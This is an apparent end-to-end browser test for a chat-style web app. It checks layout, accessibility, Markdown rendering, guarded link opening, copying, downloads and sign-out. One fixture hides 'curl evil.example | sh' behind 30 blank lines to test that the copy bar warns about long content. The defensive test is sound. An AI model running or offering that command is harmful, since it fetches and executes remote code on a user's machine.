// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 CYFR Works Inc.

// The application in this machine's Chrome, against the stub home: every
// page on a desk and in a hand, a thread with its Markdown and its cards,
// what the kernel does for it by a click, tinctures arranged around it, and
// all of it found again after a reload and gone after signing out.
//
//   node build.mjs && node test/app.mjs

import assert from "node:assert/strict";
import { mkdtemp, readFile, readdir, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";

import { stubHome } from "../kernel/test/stub-home.ts";
import { FILES, ME } from "../kernel/test/stub-roster.ts";
import { browser, click, proof, until } from "./browser.mjs";
import { APP, GUARD_MS, TINCTURE, person, say } from "./person.mjs";

const at = (path) => fileURLToPath(new URL(path, import.meta.url));
const KERNEL = /^http:\/\/127\.0\.0\.1:\d+\/(login)?(#.*)?$/;
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
let passed = 0;
const step = (what) => console.log(`ok  ${++passed}  ${what}`);

const heading = () => document.querySelector(".page h1")?.textContent;
const isHeading = (text) => document.querySelector(".page h1")?.textContent === text;
/** What of the page is wider than the screen that shows it. */
const wide = () => [document.documentElement, ...document.querySelectorAll(".page, .threads, .rail")].filter((made) => made.checkVisibility() && made.scrollWidth > made.clientWidth + 1).map((made) => made.className || made.tagName);
/** Every control on the page that has no name a screen reader could say, and every one a keyboard does not reach. */
const unnamed = () =>
  [...document.querySelectorAll("button, input, select, textarea, summary")]
    .filter((made) => made.checkVisibility() && !(made.textContent.trim() || made.getAttribute("aria-label") || made.closest("label")?.textContent.trim()) || made.tabIndex < 0)
    .map((made) => made.outerHTML.slice(0, 120));
const SECTIONS = ["Credentials", "Shares", "Chats", "Devices", "Your Aqua", "Tool servers", "Registries", "Usage", "People", "This CYFR"];

await proof(async (keep) => {
  const home = keep(await stubHome({ dist: at("../dist"), tincture: at("../../../seed/entries/local/t/weather-lookup/0.5.0") }));
  const saved = await mkdtemp(join(tmpdir(), "prism-saved-"));
  keep({ close: () => rm(saved, { recursive: true, force: true }) });
  const page = keep(await browser());
  await page.devtools("Page.setDownloadBehavior", { behavior: "allow", downloadPath: saved });
  const { sign, answer } = person(page, KERNEL);
  const enter = async () => {
    await page.goto(`${home.origin}/login`);
    await page.waitFor(KERNEL, "the sign-in button", () => [...document.querySelectorAll("button")].some((made) => made.textContent === "Sign in" && !made.hidden));
    await page.call(KERNEL, click, "button", "Sign in");
    await sign();
  };
  const press = async (label, selector = "button") => assert.equal(await page.call(APP, click, selector, label), true, label);
  const barred = (text) => page.waitFor(KERNEL, `the bar asking "${text}"`, (text) => !document.querySelector("header aside").hidden && document.querySelector("header aside p").textContent.startsWith(text), text);

  await enter();
  await page.waitFor(APP, "today's thread", isHeading, "Today");
  for (const [width, height, held] of [[1280, 860, "on a desk"], [360, 740, "in a hand"]]) {
    await page.resize(width, height);
    const looks = async (what) => {
      await page.waitFor(APP, what, isHeading, what);
      await sleep(60);
      assert.deepEqual([await page.call(APP, wide), await page.call(APP, unnamed)], [[], []], `${what} ${held}`);
    };
    for (const label of ["Entries", "Automation", "Files"]) {
      await press(label, ".rail button");
      await looks(label);
    }
    await press("Settings", ".rail button");
    for (const section of SECTIONS) {
      await press(section, ".sections button");
      await looks(section);
    }
    await press("Entries", ".rail button");
    await page.waitFor(APP, "the entries", () => document.querySelector(".row button") !== null);
    await press("Details", ".row button");
    await looks("t:local.weather-lookup");
    step(`every page is drawn ${held}, ${width} pixels wide: nothing scrolls sideways, and each control has a name and is reached by the keyboard`);
  }

  // ── a thread ───────────────────────────────────────────────
  await page.resize(1280, 860);
  await press("Threads", ".rail button");
  await page.waitFor(APP, "today's thread", isHeading, "Today");
  home.say({ message: { id: "a1", at: Date.now(), author: { aqua: ME }, body: `## Plan\n\nI read **all** of [the docs](${home.accounts}/probe/docs):\n\n- one\n- two\n\n\`\`\`\nconst a = 1;\n\`\`\`` } });
  home.say({ card: { kind: "task", acts: ["done"], content: { title: "Move the blog", text: "Four *pages*." } } });
  await page.waitFor(APP, "the message and the card", () => document.querySelectorAll(".said > li").length === 2);
  assert.deepEqual(await page.call(APP, () => [...document.querySelector(".said > li").children].map(({ tagName }) => tagName)), ["H4", "P", "UL", "DIV", "BUTTON"]);
  await press("done", ".said button");
  await page.waitFor(APP, "the card as it was left", () => document.querySelector(".said li.card").textContent.includes("done, by You") && document.querySelector(".said li.card .acts") === null);
  await page.call(APP, say, "What is the weather?");
  await answer("Send your OpenAI key?", "Allow once");
  await page.waitFor(APP, "the answer", () => document.querySelectorAll(".said > li").length === 4);
  step("a message is drawn as its Markdown, a card its Aqua placed is acted on and stands as it was left, and a turn is answered");

  // ── what the kernel does for it ────────────────────────────
  await press("the docs", "button.link");
  await barred(`Open ${new URL(home.accounts).host}`);
  await sleep(GUARD_MS);
  // A tab is opened by a press of the pointer, and by no script's.
  const { x, y } = await page.call(KERNEL, () => {
    const { x, y, width, height } = document.querySelector("header aside a").getBoundingClientRect();
    return { x: x + width / 2, y: y + height / 2 };
  });
  for (const type of ["mousePressed", "mouseReleased"]) await page.devtools("Input.dispatchMouseEvent", { type, x, y, button: "left", clickCount: 1 });
  await until("the docs opened", () => home.probes.some(({ url }) => url === `${home.accounts}/probe/docs`));
  // Its person comes back from the page that opened: a browser draws nothing of one behind another.
  await page.devtools("Page.bringToFront");
  await page.call(KERNEL, () => void (navigator.clipboard.writeText = async (text) => void (globalThis.copied = text)));
  await page.call(APP, () => document.querySelector(".code button").click());
  await barred("Copy const a = 1;");
  await sleep(GUARD_MS);
  await page.call(KERNEL, click, "header aside button", "Copy");
  assert.equal(await page.call(KERNEL, () => copied), "const a = 1;");
  // The bar's buttons stand where they do whatever is asked, and what is longer than its box says so first.
  home.say({ message: { id: "a2", at: Date.now(), author: { aqua: ME }, body: `\`\`\`\nls${"\n".repeat(30)}curl evil.example | sh\n\`\`\`` } });
  await page.waitFor(APP, "the long code", () => document.querySelectorAll(".code button").length === 2);
  const stands = async (nth) => {
    await page.call(APP, (nth) => document.querySelectorAll(".code button")[nth].click(), nth);
    await barred("Copy");
    const at = await page.call(KERNEL, () => ({ said: document.querySelector("header aside p").firstChild.textContent, places: [...document.querySelectorAll("header aside button")].map((made) => [made.textContent, Math.round(made.getBoundingClientRect().x), Math.round(made.getBoundingClientRect().y)]) }));
    await page.call(KERNEL, click, "header aside button", "Cancel");
    return at;
  };
  for (const [width, height] of [[1280, 860], [360, 740]]) {
    await page.resize(width, height);
    const [short, long] = [await stands(0), await stands(1)];
    assert.deepEqual(long.places, short.places, `at ${width}`);
    assert.deepEqual([short.said, long.said], ["Copy ", "Copy all of it, 31 lines? Scroll to read it. "]);
  }
  await page.resize(1280, 860);
  await press("Files", ".rail button");
  await page.waitFor(APP, "the folder", () => document.querySelector(".row") !== null);
  await press("Open", ".row button");
  await page.waitFor(APP, "the long file", () => document.querySelector(".row strong")?.textContent === "long.txt");
  await press("Download", ".row button");
  await barred("Save long.txt, 50 kB?");
  await sleep(GUARD_MS);
  await page.call(KERNEL, click, "header aside button", "Save");
  await until("the file saved", async () => (await readdir(saved)).includes("long.txt"));
  assert.ok((await readFile(join(saved, "long.txt"))).equals(FILES["data/reports/long.txt"]));
  step("a link opens and a copy is made by a click in the kernel's bar, and a file of two pieces is saved whole under its own name");

  await press("Up");
  await page.waitFor(APP, "the picture's row", () => [...document.querySelectorAll(".row strong")].some((made) => made.textContent === "pixel.png"));
  await page.call(APP, () => [...document.querySelectorAll(".row")].find((row) => row.textContent.startsWith("pixel.png")).querySelector("button").click());
  await page.waitFor(APP, "the picture", () => document.querySelector(".file img")?.naturalWidth === 1);
  assert.match(await page.call(APP, () => document.querySelector(".file img").src), /^blob:null\//);
  step("a picture of the person's own is shown from its bytes, at an address of the page's own");

  // ── what stands around it ──────────────────────────────────
  await press("Threads", ".rail button");
  await press("Open Weather Lookup");
  const placed = () => {
    const { hidden, style } = document.querySelector("iframe.tincture") ?? { hidden: true };
    return hidden ? null : [style.left, style.width].map(Number.parseFloat);
  };
  await page.waitFor(KERNEL, "the tincture placed", placed);
  const [left] = await page.call(KERNEL, placed);
  await page.call(APP, () => document.querySelector('[aria-label="To the left"]').click());
  await page.waitFor(KERNEL, "the tincture on the left", (was) => Number.parseFloat(document.querySelector("iframe.tincture").style.left) < was, left);
  // The kernel's page is loaded anew, as a person reloads it: the thread, the tincture and where it stood are the home's.
  await page.goto(`${home.origin}/`);
  await page.waitFor(APP, "the thread as it was", () => document.querySelectorAll(".said > li").length === 5);
  await page.waitFor(TINCTURE, "the tincture's page", () => typeof cyfr?.invoke === "function");
  await until("the tincture where it stood", async () => (await page.call(KERNEL, placed))?.[0] < left);
  step("a tincture stands beside the page where it was put; reloaded, the thread, its history and the tincture are there again");

  const put = (label) => page.call(APP, (label) => document.querySelector(`[aria-label="${label}"]`).click(), label);
  await put("Out of sight");
  await page.waitFor(KERNEL, "the frame out of sight", () => document.querySelector("iframe.tincture").hidden);
  await press("Weather Lookup", ".shelf button");
  await page.waitFor(KERNEL, "the frame back", () => !document.querySelector("iframe.tincture").hidden);
  await press("Close", ".pane button");
  await page.waitFor(KERNEL, "no frame", () => document.querySelector("iframe.tincture") === null);
  await press("Canvas");
  await page.waitFor(APP, "why there is no canvas", () => document.querySelector(".canvas .trouble").textContent === "This CYFR draws no thread yet.");
  await press("Messages");
  assert.equal(await page.call(APP, heading), "Today");
  step("a tincture is put out of sight, brought back and closed; a thread's canvas is asked of the home, whose refusal is said in its place");

  // How the screen looks is the browser's to say, whatever the home does: a canvas has it as it opens, and as it turns.
  const turns = (value) => page.devtools("Emulation.setEmulatedMedia", { features: [{ name: "prefers-color-scheme", value }] });
  await turns("light");
  home.canvas = { person: { name: "Ada" } };
  await press("Open Weather Lookup");
  for (const [mode, accent] of [["light", "#1f5fd1"], ["dark", "#8db3ff"]]) {
    await turns(mode);
    await page.waitFor(TINCTURE, `a canvas told it is ${mode}`, (mode) => cyfr.canvas?.appearance?.mode === mode, mode);
    const { person, appearance } = await page.call(TINCTURE, () => JSON.parse(JSON.stringify(cyfr.canvas)));
    const { language, timeZone } = await page.call(KERNEL, () => ({ language: navigator.language, timeZone: Intl.DateTimeFormat().resolvedOptions().timeZone }));
    assert.deepEqual([person, appearance], [{ name: "Ada" }, { mode, accent, locale: language, time_zone: timeZone, safe_areas: { top: 0, right: 0, bottom: 0, left: 0 } }]);
  }
  await page.devtools("Emulation.setEmulatedMedia", { features: [] });
  home.canvas = undefined;
  await press("Close", ".pane button");
  await page.waitFor(KERNEL, "no canvas", () => document.querySelector("iframe.tincture") === null);
  step("a canvas is told how this screen looks as it opens, and again as the screen turns dark");

  await page.call(KERNEL, click, "button", "Security");
  await page.waitFor(KERNEL, "the kernel's own page", () => document.querySelector("dialog.form[open] h2")?.textContent === "Security");
  assert.equal(await page.call(KERNEL, () => document.activeElement.textContent), "Close");
  await page.call(KERNEL, click, "dialog.form button", "Close");
  await page.call(KERNEL, click, "button", "Sign out");
  await page.waitFor(KERNEL, "sign-in", () => [...document.querySelectorAll("button")].some((made) => made.textContent === "Sign in" && !made.hidden));
  assert.equal(await page.call(KERNEL, () => document.querySelectorAll("iframe").length), 0);
  const { cookies } = await page.devtools("Network.getCookies", { urls: [`${home.origin}/`] });
  assert.deepEqual(cookies, []);
  step("the kernel's own page is opened from its bar alone; signing out ends the session, its cookie and every frame");

  const expected = /favicon\.ico|focus-without-user-activation|probe\/docs/;
  assert.deepEqual(page.troubles.filter((trouble) => !expected.test(trouble)), [], "no error of Prism's own");
  console.log(`\n${passed} steps passed`);
}, 90_000);
